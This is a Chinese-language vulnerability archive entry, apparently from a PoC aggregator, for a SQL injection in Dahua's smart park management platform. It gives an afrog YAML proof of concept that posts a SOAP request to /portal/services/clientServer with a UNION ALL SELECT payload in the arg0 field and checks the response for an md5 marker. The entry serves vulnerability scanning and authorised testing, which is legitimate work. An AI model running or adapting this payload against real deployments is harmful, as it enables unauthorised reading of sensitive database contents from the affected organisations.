---
title: 'dahua-smartpark-sql-inject: 大华智慧园区综合管理平台SQL注入'
cve: ''
severity: 高危
type: ''
vendor: 大华
product: 大华智慧园区综合管理平台
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/dahua-smartpark-sql-inject.yaml
biupoc_url: https://poc.biu.life/ti/g0LQXQKtt6E23r23Lrm4HOzEzpMHurjXLd_oK83uNKMq7vsdJZEfM_gynjS3ufRNTidi_-Ny5qnjwFDbGTeOqoZ1LkNQMLRRHvhwlPZOX4LJYKe9eRtscue2z1_8BEsyd9STlw
references:
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/%E5%A4%A7%E5%8D%8E/%E5%A4%A7%E5%8D%8E%E6%99%BA%E6%85%A7%E5%9B%AD%E5%8C%BA%E7%BB%BC%E5%90%88%E7%AE%A1%E7%90%86%E5%B9%B3%E5%8F%B0pageJson%E5%AD%98%E5%9C%A8SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
- https://peiqi.wgpsec.org/wiki/iot/%E5%A4%A7%E5%8D%8E/%E5%A4%A7%E5%8D%8E%20%E6%99%BA%E6%85%A7%E5%9B%AD%E5%8C%BA%E7%BB%BC%E5%90%88%E7%AE%A1%E7%90%86%E5%B9%B3%E5%8F%B0%20getFaceCapture%20SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.html
- https://github.com/ibaiw/2023Hvv/blob/main/%E5%A4%A7%E5%8D%8E%E6%99%BA%E6%85%A7%E5%9B%AD%E5%8C%BA%E7%BB%BC%E5%90%88%E7%AE%A1%E7%90%86%E5%B9%B3%E5%8F%B0%20searchJson%20SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
- https://cloud.tencent.com/developer/article/2396480
- https://www.cnvd.org.cn/flaw/show/CNVD-2024-47764
- https://cn-sec.com/archives/2636764.html
- https://www.cnblogs.com/pursue-security/p/17663954.html
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/%E5%A4%A7%E5%8D%8E/%E5%A4%A7%E5%8D%8E%E6%99%BA%E6%85%A7%E5%9B%AD%E5%8C%BAclientServer%E6%8E%A5%E5%8F%A3SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
- https://cloud.tencent.com/developer/article/2396481
---

# dahua-smartpark-sql-inject: 大华智慧园区综合管理平台SQL注入

> 数据来源：[BiuPoC](https://poc.biu.life/ti/g0LQXQKtt6E23r23Lrm4HOzEzpMHurjXLd_oK83uNKMq7vsdJZEfM_gynjS3ufRNTidi_-Ny5qnjwFDbGTeOqoZ1LkNQMLRRHvhwlPZOX4LJYKe9eRtscue2z1_8BEsyd9STlw) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：大华智慧园区综合管理平台
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

大华智慧园区综合管理平台clientServer接口处未对用户的输入进行过滤，存在sql注入，可获取敏感信息。

## PoC

```yaml
id: dahua-smartpark-sql-inject
info:
  name: 大华智慧园区综合管理平台SQL注入
  author: laohuan12138
  severity: high
  verified: true
  description: |-
    大华智慧园区综合管理平台clientServer接口处未对用户的输入进行过滤，存在sql注入，可获取敏感信息。
  reference:
    - https://mp.weixin.qq.com/s/JzQ0duMAavWYt6suX_MFqg
  tags: dahua,sql
  created: 2024/04/08

set:
  num: randomInt(100000, 999999)

rules:
  r0:
    request:
      method: POST
      path: /portal/services/clientServer
      headers:
        Content-Type: text/xml;charset=UTF-8
      body: |
        <soapenv:Envelope xmlns:soapenv="http://schemas.xmlsoap.org/soap/envelope/" xmlns:cli="http://clientServer.webservice.dssc.dahua.com">
        <soapenv:Header/>
        <soapenv:Body>
        <cli:getGroupInfoListByGroupId>
        <!--type: string-->
        <arg0>-5398) UNION ALL SELECT 5336,5336,5336,5336,md5({{num}})-- -</arg0>
        <!--type: long-->
        <arg1>10</arg1>
        </cli:getGroupInfoListByGroupId>
        </soapenv:Body>
        </soapenv:
    expression: response.status == 200 && response.body.bcontains(b"groupdetail") && response.body.bcontains(bytes(md5(string(num))))

expression: r0()
```

独立文件：[`pocs/2025/2025_dahua-smartpark-sql-inject-大华智慧园区综合管理平台sql注入.yaml`](../../pocs/2025/2025_dahua-smartpark-sql-inject-大华智慧园区综合管理平台sql注入.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/dahua-smartpark-sql-inject.yaml
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/%E5%A4%A7%E5%8D%8E/%E5%A4%A7%E5%8D%8E%E6%99%BA%E6%85%A7%E5%9B%AD%E5%8C%BA%E7%BB%BC%E5%90%88%E7%AE%A1%E7%90%86%E5%B9%B3%E5%8F%B0pageJson%E5%AD%98%E5%9C%A8SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
- https://peiqi.wgpsec.org/wiki/iot/%E5%A4%A7%E5%8D%8E/%E5%A4%A7%E5%8D%8E%20%E6%99%BA%E6%85%A7%E5%9B%AD%E5%8C%BA%E7%BB%BC%E5%90%88%E7%AE%A1%E7%90%86%E5%B9%B3%E5%8F%B0%20getFaceCapture%20SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.html
- https://github.com/ibaiw/2023Hvv/blob/main/%E5%A4%A7%E5%8D%8E%E6%99%BA%E6%85%A7%E5%9B%AD%E5%8C%BA%E7%BB%BC%E5%90%88%E7%AE%A1%E7%90%86%E5%B9%B3%E5%8F%B0%20searchJson%20SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
- https://cloud.tencent.com/developer/article/2396480
- https://www.cnvd.org.cn/flaw/show/CNVD-2024-47764
- https://cn-sec.com/archives/2636764.html
- https://www.cnblogs.com/pursue-security/p/17663954.html
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/%E5%A4%A7%E5%8D%8E/%E5%A4%A7%E5%8D%8E%E6%99%BA%E6%85%A7%E5%9B%AD%E5%8C%BAclientServer%E6%8E%A5%E5%8F%A3SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
- https://cloud.tencent.com/developer/article/2396481
